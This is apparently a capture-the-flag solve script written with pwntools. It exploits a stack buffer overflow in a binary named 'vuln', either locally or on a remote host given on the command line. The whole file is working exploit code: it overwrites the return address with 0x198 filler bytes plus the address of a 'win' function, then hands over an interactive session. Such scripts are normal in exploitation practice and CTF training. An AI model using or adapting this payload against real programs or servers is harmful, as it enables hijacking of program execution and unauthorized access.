from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./vuln"
exe = ELF(_path)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    return p64(_data, endian = 'little')

chall = conn()

_win = 0x4011d6

def main():
    payload = b'a' * 0x198 + p(_win)
    chall.sendlineafter(b'text:', payload)
    chall.interactive()

if __name__ == "__main__":
    main()
